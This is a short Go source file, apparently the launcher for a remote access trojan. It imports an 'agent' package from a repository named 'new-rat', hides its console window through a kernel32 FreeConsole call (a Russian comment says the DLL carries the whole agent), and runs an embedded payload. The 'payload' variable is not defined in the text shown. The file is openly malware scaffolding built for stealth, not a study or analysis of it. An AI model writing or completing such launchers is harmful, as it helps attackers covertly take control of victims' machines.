package main

import (
	"syscall"

	"github.com/P0leno/new-rat/agent"
)

func main() {
	// окно не держим; DLL несёт весь агент
	syscall.NewLazyDLL("kernel32.dll").NewProc("FreeConsole").Call()
	_ = agent.RunEmbedded(payload)
}
